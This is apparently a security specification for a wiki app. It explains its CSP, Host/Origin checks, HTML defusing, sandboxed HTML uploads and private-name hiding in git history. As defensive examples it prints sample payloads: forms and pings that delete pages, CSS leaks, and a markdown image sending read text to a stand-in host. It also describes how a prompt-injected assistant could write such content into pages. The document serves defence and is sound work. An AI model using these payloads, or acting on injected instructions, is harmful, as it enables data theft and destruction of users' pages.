A pack already being sent then is sent to its end (at most ten minutes, `clonePackTimeout`), and the next request finds nothing.

## Host and Origin

### The Host check

The `Host` check stops DNS rebinding: a rebinding page's `Host` is its own name.
The request checks around every route (`checks` in `go/internal/web/server.go`) first validate the `Host` header (`hostAllowed`).

| Setting | Hosts let in |
|---------|--------------|
| Default | `localhost`, `127.0.0.1`, `[::1]` (`allowedHosts`) |
| `hosts` set (the settings file, comma-separated) | Those, and the names in `hosts` |
| `ZONE_ALLOW_REMOTE=1` in `.env`, no `hosts` | Those, and any IP address and names in `.internal` |

Each is let in at any port (Zonewiki may listen on another, `--addr :8080`) and without case (`HostName`).

`ZONE_ALLOW_REMOTE=1` without `hosts` lets in LAN access by IP with nothing to set up, and `host.containers.internal`, as an assistant in a container reaches Zonewiki.
No other name gets in: rebinding needs a name its attacker controls, and an address can't be rebound, nor a name in `.internal`, which is never handed out.
A name Zonewiki is opened by (`nas.local`, the machine's) goes in `hosts` then.

**A refused `Host`** is answered 400 with how a name of the wiki's gets in ("Zonewiki isn't reached by the name "nas.local". If it is this wiki's, an admin adds it to hosts …").
The log names it, once a name, for the first 20 names (`hostRefused`).

Behind a reverse proxy on the same host, `hosts` alone is enough (the port stays on loopback).

### The Origin check

Cross-site writes are refused (`crossSite`, checked after the Host check).
A POST, PUT, PATCH or DELETE whose `Origin` header names another site, or is `null` (a sandboxed iframe), gets 403.
A request that came over HTTPS (`isHTTPS`: a proxy's `X-Forwarded-Proto: https`) needs an `https` Origin too:
a page on `http://` of the same host (one a network attacker may serve) can't write.
Over plain http only the host and port are compared, so a proxy that ends TLS without passing `X-Forwarded-Proto` works as before.
Requests without `Origin` (curl, scripts) are allowed.
`/oauth/token`, `/oauth/revoke` and `/oauth/register` take a write from any origin (`oauthOpen`): an assistant's client calls them, and they act on nothing a cookie gives (OAuth for `/mcp`, above).

Without it any web page could post a form to `localhost:5080` and delete or overwrite pages, or write tasks (the tasks API parses text/plain bodies, which need no CORS preflight).
Raw HTML in markdown would turn such an overwrite into a stored script.

Behind a reverse proxy the proxy must pass the original `Host` through, or same-origin writes would be refused.

## The page policy

Pages render their raw HTML as written, and pages are also written by AI clients over MCP, which may have read a prompt injection in a mail or a web page.
So every response carries a `Content-Security-Policy` that limits what a page can run, load and send (`pageCSP`, `contentPolicy` in `go/internal/web/security.go`).
Zonewiki defuses what a policy can't stop.

### The policy

Every response carries these headers:

| Header, directive | Value | What it stops |
|-------------------|-------|---------------|
| `script-src` | `'self'` | Scripts in pages (Scripts in pages don't run, below) |
| `object-src` | `'none'` | Plugins |
| `base-uri` | `'self'` | A `<base>` that re-points Zonewiki's relative script paths |
| `form-action` | `'self'` | A form in a page that posts elsewhere |
| `default-src` | `'self'` | Anything loaded from another host (A page loads nothing from other hosts, below) |
| `img-src`, `media-src` | `'self' data: blob:`, and the hosts of `external-content` | Images and media from elsewhere |
| `frame-src` | `'self'`, and the hosts of `external-content` | Frames from elsewhere |
| `font-src` | `'self' data:` | Fonts from elsewhere |
| `connect-src` | `'self'` | Requests from a script to elsewhere |
| `style-src` | `'self' 'unsafe-inline'` | Stylesheets from elsewhere; inline styles stay |
| `frame-ancestors` | `'none'` (an upload: `'self'`) | Framing (Framing, below); added to a response's own policy |
| `X-Frame-Options` | `DENY` (an upload: `SAMEORIGIN`) | The same, for browsers without CSP |
| `X-Content-Type-Options` | `nosniff` | A JSON or text response run as a script |
| `Referrer-Policy` | `same-origin` | Another site told the page's address |
| `X-DNS-Prefetch-Control` | `off` | The browser looking up the host names a page links to before they are followed (Chromium may on plain `http://`): a name can carry what the page's writer wants sent |
| `Cache-Control` (HTML; a link's preview card) | `no-store` | A page kept by the browser |

A share link's answers have a stricter policy of their own (What a share link answers, above).

Don't add a source to the policy.
Tests: `TestProduction` in `tests/test_routes.py`; the browser tests fail on any CSP violation of Zonewiki's own pages (`docs/spec/testing.md`).

### Scripts in pages don't run

A `<script>`, an `onerror=` handler or a `javascript:` link in a page would otherwise run with the user's session.
It could read, rewrite or send away the whole wiki.

Under `script-src 'self'`, without `'unsafe-inline'` or `'unsafe-eval'`, only Zonewiki's own script files run.
Zonewiki has no inline scripts, `on…=` handlers or `eval`; the browser tests fail on any CSP violation of Zonewiki's own pages (`docs/spec/testing.md`).
This holds in the editor's and search's previews and the task cards' notes and comments too, which insert rendered HTML: each as `trusted()` HTML put in with `putHtml` (HTML in the browser is escaped by default).

`script-src 'self'` trusts Zonewiki's own origin, so no response of Zonewiki's may run as a script by accident:

- `X-Content-Type-Options: nosniff` on every response, so no JSON or text response runs as one.
- An upload not shown inline goes out as `application/octet-stream` (`serveUpload`), so an uploaded `.js` can't be loaded by `<script src>`.
- An uploaded HTML file runs its scripts in a sealed frame alone (HTML files, below).
- An upload is shown inline only as a type on a list (`inlineTypes` in `go/internal/web/uploadsweb.go`): the common pictures, sound and film, PDF, plain text, and SVG with a sandbox policy of its own, which runs none of its scripts.
  Never as whatever else the host's mime table names (`image/svg+xml-compressed` for `.svgz`): that is a download.

### No form in a page posts to Zonewiki

A form in a page is defused (`defuseHTML` in `go/internal/render/rawhtml.go`).
A post from it to Zonewiki is same-origin, so the Origin check lets it through.
One click on a page another user wrote, or an assistant that read a prompt injection, would then delete or overwrite the viewer's pages: `<form method=post action="/delete/…">`, or a `<button formaction=…>` or `<button form=…>` borrowing one of Zonewiki's own forms.

So in a page's raw HTML, and in task descriptions and comments, these tags show as text (their `<` is escaped):

- those that make or submit a form: `form`, `input`, `button`, `select`, `textarea`, `option`, `optgroup`, `datalist`, `fieldset`, `keygen`, `isindex`;
- those that change what the page is: `meta` (a refresh to another site), `base`;
- `link`, by which a browser looks a host's name up (A page loads nothing from other hosts, below);
- SVG's animations, `set`, `animate`, `animateMotion` and `animateTransform`: they can give a link an address that no `href` in the page spells, so no check sees it. The animation is lost;
- `script`. None in a page runs (Scripts in pages don't run, above), but a `<script type="application/json">` is data, and Zonewiki's own scripts read such a block (A page brings its tasks along in `docs/spec/tasks.md`). So a script element in a page is always Zonewiki's.

Zonewiki's own checkboxes and controls aren't raw HTML and stay.
The rest of a page's HTML (images, links, iframes, styles) stays allowed, as far as it loads from Zonewiki itself (A page loads nothing from other hosts, below).

The sections below close the other ways to the same click.

#### Raw HTML ends its own tags

Raw HTML can leave a tag open, and what is rendered next can be plain text: an item of a tight list, after `<pre></pre><iframe`.
A browser read that text as the tag's attributes, a `srcdoc` with a form in it among them, which none of the rules below had seen.

So raw HTML is followed by `<!--"'>-->` (`endTags` in `go/internal/render/rawhtml.go`): it ends an open tag, whatever quote it is open in, and is a comment otherwise.
Raw HTML whose every tag is plainly whole (`wholeTagsRE`) gets nothing.

#### An iframe's srcdoc is renamed

An iframe's `srcdoc` becomes `data-defused-srcdoc`, so the frame is empty.
A `srcdoc` is a document of the page's own origin and policy, and a form in it would be written with entities (`&lt;form`), which the tag check can't see.

It is renamed wherever `srcdoc` is followed by `=` (or ends the raw HTML, since what is rendered next may start with the `=`), not only inside what a pattern takes for a tag.
A browser ends tags and quoted values by its own rules: in `<iframe a=b' srcdoc=…>` the quote belongs to `a`'s value, and a pattern that read it otherwise would let the attribute through.

#### A link's ping is renamed

A link's `ping` becomes `data-defused-ping`, wherever `ping` is a name of its own followed by `=` (not `data-ping=` or `mapping=`).
A followed link posts to each URL in its `ping`, same-origin and with the viewer's cookie (Chromium and Safari send pings by default).
So `<a href="/page/index" ping="/delete/plans">Read on</a>` would delete a page with the click that reads on.

An `attributionsrc` (attribution reporting, in some Chromium browsers) becomes `data-defused-attributionsrc` likewise, on any element, with a value or none: the browser asks each URL in it as the page shows (a picture's) or with the click (a link's), with the viewer's cookie, and as a script's fetch (`empty`), so A part of a page comes from few routes (below) doesn't stop it.
Without a value it has no `=` to be known by, so in raw HTML the word alone is renamed in a sentence or an address too (a link to a page or a picture of that name, written as raw HTML, finds nothing).

The request checks also refuse a ping that gets past the render (403 "A link's ping changes nothing"; `isPing` in `go/internal/web/security.go`): a request with a `Ping-To` or `Ping-From` header, or of type `text/ping`.

#### A diagram makes no form either

Mermaid's labels are HTML, which its `strict` level cleans with DOMPurify's defaults, and those keep `form`, `input`, `button` and `action`.
A label `<form method='post' action='/delete/…'>` would post to Zonewiki with one click, in a page, a preview, a task's notes or comments.

So the labels are cleaned of form controls, `meta`, `base`, `link`, `script`, frames, `style`, ids and names (`dompurifyConfig` in `js/figures.js`, kept from a diagram's own settings by `secure`).
What of these the drawn SVG has anyway is taken out before it goes into the page (`defuseDiagram`).
A diagram enlarged is a copy of those cleaned nodes, never put together from text again (`js/enlarge.js`), in an element marked `data-rendered` (below).

#### A click submits only a form Zonewiki put there

This is the line behind the ones above (`js/forms.js`, before any of Zonewiki's own handlers, in the capture phase).
A submit is cancelled:

- **from a `<dialog>` that isn't open.**
  A page's own `<style>` could show the page's closed Delete dialog and lay its button over the whole page, transparent, so the reader's next click anywhere deleted the page.
  CSS can show a dialog but not open it.
- **from a form inside what Zonewiki renders from text** (`[data-rendered]`: a page's article, the editor's and search's previews, a task's notes and comments, a slide, a diagram, the side column's headings).
  The exception is a form of Zonewiki's own task lists there, in the list's own elements: the list, its dialogs, its no-list line.
  Their ids start with `tasks-app`, `task-` or `tasks-no-list`, which a page's ids can't (A page's ids and names are its own, below), nor a diagram's.

#### A task's text has no style element

A page's `<style>` styles that page.
A task's notes and comments go with the task onto every page that shows its list, the reader's own among them.
So a `<style>` there shows as text (`Env.NoStyle`, `renderNotes`); inline `style=` stays.

A page's writer can lay an embedded task's checkbox under a click by styling: the reader ticks only what they may tick, and it can be undone.

#### A page's ids and names are its own

Zonewiki's scripts find their elements by id (`getElementById`), and the browser makes globals of names (`window.katex`).
So an element in a page that came first with one of Zonewiki's ids would stand in for Zonewiki's: a `<data id="task-edit-id" value="…">` would aim the task dialog's save at another task.

So in a page's raw HTML, and in task descriptions and comments, every `id` and `name` gets `user-content-` in front (`idRE` in `go/internal/render/rawhtml.go`).
That holds wherever the name stands on its own before `=` (after HTML's whitespace, a `/` or a quote), so not `?id=` in a URL or `data-id=`, as `ping` is found.
A diagram's labels have none (A diagram makes no form either, above).
A `#link` to one finds it all the same (`hashTarget` in `js/util.js`).
What in a page names an element by id follows it (a label's `for`, an SVG's `url(#…)` and a `<use>`'s `href`; Raw HTML in `docs/spec/rendering.md`), so it finds the page's own and not one of Zonewiki's.
In CSS two spellings get past that: an escape (`u\72l(#modal)`, `url(\23 modal)`) and Firefox's `-moz-element(#modal)`.
They can only draw, clip or fill with one of Zonewiki's own elements, in the reader's own browser: the picture takes no click, no script or selector reads it, and nothing is sent.
A click on a label is a click on the control it is for: a page's `<label for="task-add-btn">` laid over the page, transparent, clicked a task list's **New** with the reader's every click.

A heading's id, made from its text, is never one of Zonewiki's ids either: `## Modal` would be the new note's dialog to a script, `## Mermaid` would be `window.mermaid`.
One that would be gets `user-content-` in front too (Heading ids in `docs/spec/rendering.md`).

#### Nothing takes the rendered HTML apart

The defusing holds for the HTML as it is rendered.
Taking a tag out of it joins what was on either side, which the defusing never saw: `<<a>form` comes out a form, `src<a>doc=` an `srcdoc`, `<<a>meta` a refresh to another site.
So the side column's table of contents is made from the parsed headings (`tocLabel`, The column: On this page in `docs/spec/routes.md`), not cut out of the article with its links taken out by a pattern.

### HTML in the browser is escaped by default

The browser's code builds HTML with the `html` template of `public/js/html.js` and puts it in with `putHtml`:

```js
putHtml(el, html`<li title="${task.title}"${attrs({ hidden: off, href: link })}>${name}</li>`);
```

| Part | What it does |
|------|--------------|
| `` html`…` `` | Escapes every value (`& < > " '`) in text and in a quoted attribute; in text another `html` goes in as it is and a `trusted()` as a placeholder (below), an array joined, `null`, `undefined`, `false` and `''` as nothing |
| `attrs({name: value, …})` | The attributes a tag has only sometimes, the one thing `html` takes in tag position: each value escaped and a link checked (below), `true` a bare attribute, `false`, `null`, `undefined` left out. It refuses a name that isn't `[a-zA-Z][a-zA-Z0-9:-]*`, a name starting with `on`, `style` and `srcdoc`, and a value that isn't text |
| `trusted(text)` | Marks HTML someone else made safe, let in as it is: the server's rendered markdown (`renderMd`, then `defuseHTML`), Go's `html/template`, the search's excerpts (`textsearch.Excerpt`: escaped text and `<mark>`), hljs's and mermaid's output. A comment beside each call names who sanitized it |
| `putHtml(el, h)` | The one setter of `innerHTML`; it refuses a string. It fills each `trusted()` placeholder with that part's own nodes |
| `htmlNodes(h)` | The nodes of an `Html`, to append (the hidden task app's markup) |

`html` reads the template's fixed text to know where each value stands, as the browser's parser would (only the HTML spaces end a name, a `/` ends an attribute's name, what follows a non-empty `attrs()` is a new attribute), and refuses (throws) what escaping can't make safe:

- a value in an unquoted attribute value (`href=${x}`): a space or a `>` in it starts another attribute; the fix is to write the quotes;
- anything but `attrs()` (or `''`) in tag position (`<b ${x}>`): a string would be an attribute, and an `html` fragment was made reading ` href="…"` as text, so its link was never checked;
- an `html`, `trusted()` or `attrs()` in an attribute value: its quotes would end the value, and its link would go unchecked; only a plain value goes there;
- a value inside an `on…`, `style` or `srcdoc` attribute, which is script, CSS or a document: an escaped `<form>` in `srcdoc` is a form again;
- a value inside `<script>`, `<style>` or a comment, where entities mean nothing;
- `true` or an object (`${a || b}` that gave true, a task): a mistake, not text;
- a template that ends inside a tag, a script, a style or a comment (`` html`<b title=` ``): put into another `html`, its holes would be read as in text.
- an `html` or `trusted()` inside `<textarea>` or `<title>`, which hold text only.

A `trusted()` in an `html` is never spliced into its text: `html` puts a placeholder there (`<template data-trusted="id">`) and keeps the part beside the text.
`putHtml` and `htmlNodes` parse the text, collect its placeholders, then replace each with its part parsed on its own, so a part that leaves a tag, an attribute, a comment or a style open (rendered markdown can: an unclosed `<!--`) spoils its own nodes only, never the template's later values; a placeholder inside a part, or written in a value (escaped), is never filled.
A placeholder the browser keeps no element for (in `<xmp>`, `<noscript>`, `<iframe>`, … it is text, in a `<template>` inert) makes `putHtml` throw rather than drop its part.
An `Html` with parts isn't text: `String(h)` throws. `putHtml(el, trusted(x))` alone is a plain `innerHTML`.

A thrown error is uncaught in the browser, and the browser tests fail on any (`tests/e2e/conftest.py`), so a misuse is found there.

A plain-text value in a `href`, `src`, `action`, `formaction`, `xlink:href` or `data`, and each entry of a `srcset`, must be a link to the web, mail or this wiki (`SAFE_HREF_RE`, read as a browser does, without tabs, line breaks and leading spaces); else it becomes `#`.
The value so far is what is checked, so after a fixed `/p/` the template's own start counts.

The CSP (Scripts in pages don't run) stays the second wall: a missed escape would be markup, a form or a fake sign-in, not a script.

New places that set HTML from text, new `trusted()` calls and new `DOMParser` parses are refused by a guard, which counts today's per file (`test_html_is_put_together_as_text_no_more_than_today` in `docs/spec/testing.md`); no place sets HTML from text today.

### A page loads nothing from other hosts

`default-src 'self'` and the directives beside it (The policy, above) stop it.
An image, frame, stylesheet or font on another host is a request whose address the page's writer chose, and so a way to send text away with no script at all.
An assistant that read a prompt injection writes `![](https://elsewhere.example/?<what it read>)`, and the reader's browser delivers it on opening the page.
A frame from elsewhere can show a sign-in form that isn't Zonewiki's.

- **A markdown image on another host is shown as a link to it** (`blockedImage` in `go/internal/render/links.go`: `<a class="external-image">` with the alt text, or the address), not as a broken image.
  Raw HTML naming another host is just not loaded.
- **Inline styles stay** (a page's own `style=`, KaTeX's, Mermaid's): a `url()` in one is an image, so under `img-src`.
- **`<link>` in a page's raw HTML shows as text** (`defusedTagRE`): `rel=dns-prefetch` makes the browser look a host name up, which no policy stops.
  And every response says `X-DNS-Prefetch-Control: off`, so the browser doesn't look up the hosts of a page's links on its own either.
- **`Referrer-Policy: same-origin`** on every response: what a page does load from elsewhere isn't told which page asked.
- **`external-content`** (the settings file) names hosts that images, media and frames may come from all the same: `upload.wikimedia.org, *.example.org`, or `*` for any (`Settings.LoadsFrom`).
  It takes host names only, each with a port or none (`media.example.org:8443`; `externalRE`), so the setting can't add a rule to the policy.
  Scripts, styles and fonts never come from elsewhere.
  A named host can be told names from the reader's view, by CSS alone: `a[href*="/plans"] { background: url(https://that.host/plans) }` in a page's `<style>` asks the host only if the view holds such a link.
  The view has links the page's writer may not know of, the reader's private pages that link to it among them; the text of a page can't be read that way.
  So name only hosts whose owner may know that, and `*` only where everyone who writes pages may.
- **Links stay links**: following one is the reader's own doing.

Tests: `TestProduction` in `tests/test_routes.py`, `test_a_page_asks_no_other_host_for_anything` in `tests/e2e/test_security.py` (whose harness fails on any request to another host).

### HTML files

An uploaded `.html` or `.htm` file (`mdtext.IsHTMLFile`, by its ending) is shown on a page in a frame, without its scripts, and by itself in its view, `/view/<its address>`, with them (An HTML file on a page in `docs/spec/rendering.md`).
Whoever may write a page may put one there, an assistant too, so the file is held to be anyone's.
What it is answered with depends on what the browser says it wants (`Sec-Fetch-Dest`; `htmlPolicy` in `go/internal/web/uploadsweb.go`):

| Asked for as | Answer |
|---|---|
| `iframe`, by its own view (`Referer`) | the document, with `htmlCSP` |
| `iframe`, by anything else | the document, with `htmlCSP` but no scripts |
| nothing said (plain `http://` but on localhost, an older browser) | the same, no scripts |
| anything else, `document` (opened by itself) among them | a download |

- **The policy is the file's own**, in its response: `sandbox allow-scripts` with `default-src 'none'`, scripts and styles inline alone, images, media and fonts from `data:` (and `blob:`) alone, no base, no form.
  So a frame a page writes as raw HTML is sealed as the renderer's is, whatever its attributes say.
- **Why no scripts on a page** (decided 2026-12-25): WebRTC gets past every policy, and a page's writer has more there than the file.
  A `<style>` can make the frame's width hang on a name in the reader's view (a private page that links there), which the file's script read and sent out; and the file could take the focus, and with it what the reader typed in Zonewiki's fields.
  The view has no text of a writer's, no name of the reader's and no field.
  A page can leave its address out of a frame's request (`referrerpolicy`), but not name another, and no page can frame the view.
- **No frame loads lazily**: a raw `loading` attribute is renamed (`lazyRE` in `go/internal/render/rawhtml.go`), as a page's style would decide whether the frame loads, and WebKit's `preconnect` (below) would tell it. A share link's pictures do load lazily: they come from the wiki alone, so no other site learns which were in sight.
- **Never `allow-same-origin`**: the file has an origin of its own, so it reads neither the page around it nor the cookies or the storage, and `connect-src` lets it ask Zonewiki nothing.
  Nor `allow-top-navigation`, `allow-popups`, `allow-forms`, `allow-modals` or `allow-downloads`.
- **The frame goes nowhere else** by the `frame-src` of the page around it, which the file's own policy can't say.
  That is why the file is never opened by itself, where a script could send the reader anywhere, and why its view is a page of Zonewiki's around the frame (`GET /view/…`, `go/internal/web/fileview.go`).
  The view has a policy of its own (`viewCSP`): no script, and a `frame-src` without the hosts of `external-content`.
- **The frame's move to an address of Zonewiki's** is a request for a part of a page, refused by every other route (below); WebKit sends the session with it, so only that refusal holds there.
- **It isn't kept** (`Cache-Control: no-store`): one address has several answers, and a download kept must not be a frame's, nor the other way round.
- `sandbox` is on Zonewiki's own frames too: whatever else answers at the address runs with no more.

What stays possible, and is accepted (decided 2026-12-24):

- **WebRTC** in the view, in Chromium and WebKit (measured 2026-12-24; Firefox sent nothing in the same test, which proves little).
  So opening the view can send out, to a host the file's writer chose, all that the file holds, what the reader types into it, and the reader's IP address.
  It can't send what the file doesn't hold: the wiki, the session.
  An assistant misled by a text it read could write such a file, as it can't with a page's own HTML.
- **`<link rel=preconnect>`** opens a connection in WebKit, on a page too, script or not: that the page was opened, and the reader's IP address.
- **The hosts of `external-content`**: on a page a link in the file may take the frame to them, to run there as what they serve; with `*` to any host.
- **A form drawn in the file**, a sign-in's say: on a page it sends nothing, and in the view the bar above it says that it is a file.
- **`history.back()`** in the view takes the reader back to the page they came from (Firefox, WebKit).
- **A busy script** can slow the view's tab.

Tests: `go/internal/web/htmlupload_test.go`; `tests/e2e/test_html_files.py`, which tries the ways out in Chromium, Firefox and WebKit.

### A part of a page comes from few routes

A page can have its reader's browser ask any address of Zonewiki's, with the reader's session and no click: an `<img>`, a `url()` in a style, an `<iframe>`.
A `GET` may do something all the same: `/groups/<space>` makes the space's home on the first visit, and `/page/<page>` marks the page's news read.
With a selector on a name in the reader's view, such a request also told the page's writer that the name is there: the home it made stood in Changes.

So a request for a part of a page is refused before any route's code runs, on every route but those that are there to give one (`partOfPage`, `partRoutes` in `go/internal/web/security.go`).
The browser says what it wants in `Sec-Fetch-Dest`: `document` (a page opened) and `empty` (a script's fetch) go on; `image`, `style`, `font`, `script`, `iframe`, `video`, `worker` and any other word, known or not, is a part.
The routes that give one:

- `/public/…`: the browser code, its styles, fonts and icons, the home-screen app's manifest;
- uploads at each of their addresses: `/uploads/…`, and the older `/_assets/…`, `/spaces/…/_assets/…` and `/_tasks/files/<id>/_assets/…`;
- `/help/screenshots/<file>`: the pictures in the manual.
- `/share/<token>/file/<name>`: a file that a shared page shows (Share links, above); the shared page itself is none.

A new route is refused until it is listed there, and one that is listed must change nothing.
The refusal (403 "Not something a page can load as a part of it") comes before the login and before anything is looked up, so it is the same for a place that is there, one that isn't, and an address of no route.
A redirect is judged again where it leads: the browser sends the header there too.

A request without the header goes on as before: curl, an MCP client, `git clone`, a browser from before 2023.
Browsers also leave it out over plain `http://`, but on localhost, so on a wiki reached that way on a network the rule holds nothing back: one more reason for HTTPS (Also know this, above).

Tests: `go/internal/web/partrequests_test.go`, which asks every route of the table; `test_a_pages_parts_open_nothing` in `tests/e2e/test_security.py`.

### Framing

Nothing frames a view of Zonewiki's, against clickjacking: `frame-ancestors 'none'` in the policy (added to an existing one) and `X-Frame-Options: DENY` (`contentPolicy`).
That holds for another site and for Zonewiki's own pages too, whose raw HTML may hold an `<iframe>` and inline styles: a transparent `/admin` or `/changes`, where one click removes a user or undoes a change, laid over a decoy.

Uploads are the exception (`frameableBySelf`, in `serveUploadFile`): a page may show a PDF, a picture, a text file or an HTML file (HTML files, above) in an `<iframe>`.
So an upload's response has `frame-ancestors 'self'` and `X-Frame-Options: SAMEORIGIN`, and an SVG's sandbox policy gets the same added.

The same trick without a frame, a page's `<style>` laying one of Zonewiki's own dialogs (closed, in the same page) over a decoy, finds its submit cancelled (A click submits only a form Zonewiki put there, above).

## Untrusted input

### A redirect goes only to Zonewiki's own paths

Where a request says where to go after (the login's `?next=`, Delete's `next`), Zonewiki goes there only when it is a path of its own (`isLocalPath`).
It starts with one `/`, and has no control character, whitespace or backslash anywhere.
Anything else goes to `/` (Delete's to the home page).

A browser reads `//elsewhere.example` as another site, drops tabs and line breaks from an address (`/<tab>/elsewhere.example` is `//elsewhere.example`), and reads `\` as `/`.
So a link to the login page with such a `next` would send whoever signs in on to a page that only looks like Zonewiki's.

The way to the login (`loginHref`: the redirect of a request without a session, a visitor's **Sign in**) puts the address asked in `next` as it was sent, a GET's query with it, so a task list or a search is there again after signing in; any other method's gives its path alone.
A query never holds a secret of Zonewiki's: an invite's, a reset's and a mail confirmation's token are in the path, an MCP token in a header. Of the login on the way to `/oauth/authorize`, the OAuth log writes the client's name and nothing else of the query.

The other redirects build their target from a page's or a list's name (`mdtext.PathURL`, `ListHref`), and OAuth's answer goes only to a redirect URI its client registered (OAuth for `/mcp`, above).

### A page's name is never a pattern to git

A page may be called anything a file may, such as `*`, `p?` or `:(glob)**/x`: the editor's routes take the slug as it is (but no line break: A name holds no line break, below).
Git reads a path it is handed as a pathspec, where such a name matches other files.
`git show <sha> -- '*.md'` is every page's diff, another user's private pages among them, and likewise a page's log, its uncommitted changes and the commit that deleted it.

So every git Zonewiki runs has `GIT_LITERAL_PATHSPECS=1` (git's `--literal-pathspecs`, in the environment `go/internal/gitrepo` gives it): a path names that one file.
A few calls turn it off: `GrepPages`, whose `*.md` is Zonewiki's own pattern, `check-ignore`, which takes names as they are and refuses the setting,
and the history's log of a part of the wiki (`logPathspecs` and the folded log in `go/internal/gitstore/historylog.go`), which writes each folder with git's `literal` magic, or for a folder's own files alone as `:(glob)` with the folder's `\`, `*`, `?` and `[` escaped.
`tests/test_privacy.py` asks for the history, versions, changes and deleted page of names that match alice's files.

### A name holds no line break

A page's name may hold anything a file's may but a control character or a backslash, and doesn't start with a double quote (`SafePath` refuses it to every route and tool, `mdtext.BadNameRune`).
Nor does an upload's name (`UploadName`) or a list's (`checkListName`).
A page so named on disk, made by hand, isn't opened by Zonewiki.

A name goes into a commit message as it is ("Update <slug>").
A line break in it would start the message's next lines, where git reads trailers.
The trailer is what says that an assistant wrote a commit (Which assistant in `docs/spec/mcp.md`), so a page saved as `notes⏎⏎Assistant: Claude` would show in Changes as an assistant's work through Claude.

Git also quotes such a name where it lists files, which the history's readers hide (Git's lists of files are read as they are, below).
Test: `test_no_name_starts_a_commit_messages_next_line` in `tests/test_changes.py`.

### Git's lists of files are read as they are

Where git lists the files of commits (Changes and the tool `history`, a page's history across a rename, the deleted pages, what Undo looks at), Zonewiki has it print them with `-z` (`LogRecords` in `go/internal/history/gitstore.go`), so a name comes as the file's own, whatever it holds.
Without `-z`, git quotes a name with a letter outside ASCII, a quote, a backslash or a control character (`"~/alice/home/_assets/K\303\274ndigung.pdf"`).
Read as a path, that text starts with no private folder, so Changes would show other users' private files and a space's files so named to everyone.

- **What isn't a clean path is no one's to see** (`cleanPath` in `CanSeePath`: relative, no part empty, `.` or `..`, no control character or backslash, not starting with a double quote).
  So a slip in reading git's output hides a file rather than showing it.
- **A path's folders are read as spelled**, as `PlaceOf` reads them (`place.StoreOf`), the tasks' folder (`<key>/_tasks/`, `inTasksFolder`) among them.
- **A commit starts in that output only after a NUL**, which no message holds, so a subject can't start another commit in the list.
- **A filtered history knows each commit's files whole**: asked for the watched pages or a folder, git still lists all files of each commit it picks (`--full-diff` in `GitLogAll`).
  Those outside the filter aren't listed, and the message names none of them that the reader doesn't see (`WikiChanges`).
  Which files the filter takes is decided as git decides it (`pathSet`: a path with a `/` after it is a folder only, never a file of that name).

### What a commit message names

A message may name what its reader doesn't see: "Move ~/alice/home/plan to main/plan", or a summary someone wrote.
Whether a reader is told a commit's own words at all is another question, asked first (What a commit says to whom in `docs/spec/rendering.md`):
one holding any file they don't see, a task's file too, or whose files git doesn't give, is told in Zonewiki's words, and one made by hand reads as written to who reads its whole repository (nobody without an account, or with a disabled one).

In every other message the names are hidden, in the text and in its Source, on Changes, a page's History and in the tool `history` alike (`HideCommitNames` and `HideSourceNames` in `CommitSaid`).
What git holds stays as it landed; where each space has its repository, a message lands without other places' names too (What a message may name as it lands, below).

| The message names | Who doesn't see it reads | It lands in another place's repository as |
|---|---|---|
| A page or file of a space or a user (`dev/plan`, `~/bob/home/x`) | "a group's page", "a private page" or "a task's file" (`HiddenAs`), without the rest of its line | the same |
| A space's or a user's folder alone (`dev/`, `~/bob`) | likewise | the same |
| A URL holding an address of one | likewise | the same |
| A space of a user the wiki doesn't have (`~/ghost/journal`, a removed user's) | likewise, whoever they are | the same |
| Any other word with a `/`, which names no place ("and/or", "open 24/7", `~/ghost` alone, a page of a space removed by hand) | written | written |
| A task list (`#hiring`), whoever sees its tasks | written | written |

- **A word is read in any case** (`StoreWords`: `Dev/plan` is a word of dev), so it is hidden however it is written.
- **A word names a place in any way it may be read** (`place.WordReadings`, `storeOrSpace`): as spelled and as its path reads cleaned, `%7E` and `~//` as a user's mark, and an address without its scheme or with other escapes as one in a URL ("zone.example/dev", "%257E/alice/home/x").
  A user's space they have is known without its `~` too, spelled as it is ("alice/journal/x").
  Whatever stands below a `~/` is somebody's, whether or not the wiki has the user, the space or its repository.
- **Where the places can't be told, every word with a `/` is hidden from everyone**: the repositories can't be listed, the spaces' files aren't read or their folder can't be listed.
  So is a page of a space the settings have whose repository is missing or can't be opened.
- **The commit's own files are hidden by their names**, whole whatever those hold (a space, a comma, a parenthesis, a quote), and the text after the name stays.
  So are the folders such a file is in, below its user's or space's own, with a `/` after them or without, and to who isn't in the main space its files' folders written with their `/`.
  They are found in any case (but for the few letters whose small form takes another number of bytes, as İ: those as they are written).
- **Any other name is hidden with the rest of its line** (`place.NameLineEnd`): a page's name may hold anything but a control character ("Plan (wombat)", "Layoffs to 2027"), so no word or sign is sure to be past it, and the line's end is.
  The message's first paragraph is one line, as git reads its subject; after it a line that starts with a space or a tab goes on with the one before, as a folded trailer's does, and any other is kept (the next trailer).
- **Who sees every file of the commit reads those files' names and folders whole** (`ownFiles`, `place.OwnWords`).
  In such a name a word of another space ("dev/plan" in `main/dev/plan`) hides that name alone, and the message goes on after it; the same path in a commit that doesn't write that page hides the rest of its line, however it is spelled.
- **A folder reads as a page does**, so the words don't tell which moved: "Move ~/alice/home/how to quit/ to main/notes/x/" reads "Move a private page to main/notes/x/".

What is shown all the same, and accepted:

- **What stands before the name**, also where it tells the page's title: `[Plan (wombat)](dev/plan)`, "dev: Plan (wombat)", "dev / Plan (wombat)".
- **A word that names no place the wiki knows**: so a page of a space removed by hand, its file and its folder gone, is named ("gone/Plan").
  A deleted space's file keeps its name, and one whose file is gone while its folder is there is known by the folder (`UnlistedSpaces`), so the pages of both stay hidden, from everyone.
- **A space's name in letters that only look like its own** ("ｄｅｖ/plan").
- **A space's name that ends a path shown** ("main/a/dev"), as it is a page's there, and an address without its scheme in the words a shown name goes on in ("main/x zone.example/dev").
- **Spellings of a user's space that Zonewiki never writes**: without its `~` and unclean or escaped ("alice//journal/x", "%61lice/journal/x"), a removed user's without it ("ghost/home/x"), and one by the words the manual has for a private space ("private/journal/x").
- **An address with a letter escaped, right after a sign** ("-%64ev/x") **or in the words a shown name goes on in** ("main/x ~/a%6Cice/home/x").

### What a message may name as it lands

Where each space has its repository, a clone gives its messages as they are, so what names a page of another place is replaced before a message lands (`otherStoresNamed` in `go/internal/store/land.go`, `place.HideOtherStores`), whatever the writer saw.
Where the wiki is kept in one store nothing is replaced.

- **What is replaced**, for good: in a summary someone wrote and in an assistant's `Source` trailer, each path of a place the settings name other than the one it lands in (a space, one not written yet too, a user's private space or folder), and each URL holding an address of one.
  It lands as who sees that one place alone would read it (the table above).
